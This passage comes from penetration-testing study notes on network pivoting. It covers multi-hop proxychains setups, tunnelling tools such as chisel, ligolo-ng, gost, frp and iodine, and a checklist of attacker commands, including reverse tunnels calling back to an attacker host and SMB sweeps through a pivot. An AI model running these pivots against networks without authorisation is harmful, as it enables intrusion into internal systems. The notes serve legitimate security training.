> [!note] reGeorg tunnels TCP over HTTP POST requests. It's slow but works when only port 80/443 egress is allowed. Requires a web shell upload vector (file upload vuln, LFI write, CMS plugin upload, etc.).

---

## Multi-Hop Proxychains

When you have two independent SOCKS proxies pointing at different pivot hops, chain them in `/etc/proxychains4.conf`. Traffic goes through each proxy in order.

```bash
# /etc/proxychains4.conf — chain two pivots
# Hop 1: a SOCKS listener on YOUR box (chisel reverse / ssh -D to pivot1)
# Hop 2: a SOCKS listener running ON pivot2, addressed by its INTERNAL IP

[ProxyList]
socks5  127.0.0.1   1080    # hop 1 — local listener into pivot1
socks5  172.16.5.19 1080    # hop 2 — pivot2's own SOCKS, dialled BY pivot1
```

```bash
# Verify chain is working
proxychains4 curl http://172.16.6.10    # only reachable via pivot1 → pivot2

# Use tools normally — proxychains handles the chain transparently
proxychains4 crackmapexec smb 172.16.6.0/24
proxychains4 xfreerdp /v:172.16.6.25 /u:admin /p:pass@123
```

> [!warning] **Only hop 1 is addressed from your box.** Every later entry is dialled *by the proxy before it*, so hop 2's address must be reachable **from pivot1** — normally pivot2's internal IP (`172.16.5.19`), never a second `127.0.0.1`. Writing `127.0.0.1` twice tells pivot1 to connect to *its own* loopback, which only works if the second proxy happens to run on pivot1 itself. Get pivot2's SOCKS listening on an interface pivot1 can reach (`ssh -D 0.0.0.0:1080` there, or chisel), then address it by that IP.

> [!tip] `strict_chain` is the active default in Kali's `/etc/proxychains4.conf` (verified) — all proxies are used in order and the chain fails loudly if one is unreachable. Switch to `dynamic_chain` if a proxy may be offline. `proxy_dns` is also on by default, so DNS resolves through the chain.

---

## Other Modern Tunneling Tools

Beyond the CPTS toolkit above, these come up constantly in real engagements — know they exist and what niche they fill:

| Tool | Niche |
|---|---|
| [gost](https://github.com/go-gost/gost) | Swiss-army Go relay — chains TCP/UDP/TLS/WS/QUIC, multi-hop, load balancing; the most flexible single binary |
| [frp](https://github.com/fatedier/frp) | Fast Reverse Proxy — production-grade reverse tunneling with a config file; extremely common on compromised infra |
| [wstunnel](https://github.com/erebe/wstunnel) | Tunnels over **WebSocket** (looks like normal HTTPS traffic) — best for egress that only allows web protocols / passes through proxies |
| [iodine](https://github.com/yarrick/iodine) | Full IP-over-DNS tunnel — more mature than dnscat2 when you need a routable link, not just C2 |

---

## Tool Selection Guide

| Scenario | Recommended tool |
|----------|----------------|
| Quick SOCKS proxy, Linux pivot | `ssh -D` + proxychains |
| Fast scanning through pivot | ligolo-ng (TUN interface, no proxychains) |
| Reach the pivot's own 127.0.0.1 services | ligolo-ng route to `240.0.0.1/32` |
| HTTP(S) traversal only, good OPSEC | chisel (reverse) |
| WebSocket-only egress / strict web proxy | wstunnel |
| Windows pivot, no SSH | netsh, Plink, or chisel Windows binary (modern Win has built-in `ssh`) |
| Multiple network hops | ligolo-ng (listener_add) or SSH -J |
| Firewall blocks all but DNS | dnscat2 / iodine |
| Firewall blocks all but ICMP | ptunnel-ng |
| Transparent routing without proxychains | sshuttle |
| Pivoting already in Metasploit session | autoroute + socks_proxy |
| macOS pivot box | native `ssh`, ligolo/chisel `darwin` builds, sshuttle (`pf`) |

---

## Quick Reference Checklist

```bash
INITIAL RECON FROM PIVOT
[ ] ip a / ifconfig — find additional interfaces/subnets
[ ] ip route / netstat -r — routing table
[ ] arp -a — cached adjacent hosts
[ ] Ping sweep internal subnet(s)

SSH TUNNELING
[ ] ssh -D 9050 <pivot> → dynamic SOCKS, configure proxychains
[ ] ssh -L <local>:<target>:<port> <pivot> → single port forward
[ ] ssh -R <pivot_port>:0.0.0.0:<local_port> <pivot> → reverse tunnel
[ ] ssh -J <pivot> <internal> → ProxyJump direct access

LIGOLO-NG (preferred for scanning; v0.6+ console workflow)
[ ] sudo ./proxy -selfcert -laddr 0.0.0.0:11601
[ ] ./agent -connect <attacker>:11601 -ignore-cert   (or -bind on the agent if no egress)
[ ] interface_create --name ligolo
[ ] interface_add_route --name ligolo --route <subnet>
[ ] session  → pick agent → tunnel_start --tun ligolo
[ ] Reach pivot's own localhost: interface_add_route --name ligolo --route 240.0.0.1/32
[ ] For double pivot: listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601

CHISEL
[ ] Reverse: sudo ./chisel server --reverse -v -p 1234 --socks5 (attacker)
[ ] ./chisel client <attacker>:1234 R:socks (pivot)
[ ] Configure proxychains: socks5 127.0.0.1 1080

METASPLOIT
[ ] use auxiliary/server/socks_proxy → background SOCKS
[ ] use post/multi/manage/autoroute → route subnet through session
[ ] portfwd add → single port forward from meterpreter

WINDOWS PIVOT
[ ] netsh portproxy → built-in, no extra tools
[ ] Plink → PuTTY SSH SOCKS proxy
[ ] chisel Windows binary → same as Linux
```

---

*Created: 2026-02-27*
*Updated: 2026-10-14*
*Model: claude-opus-5*
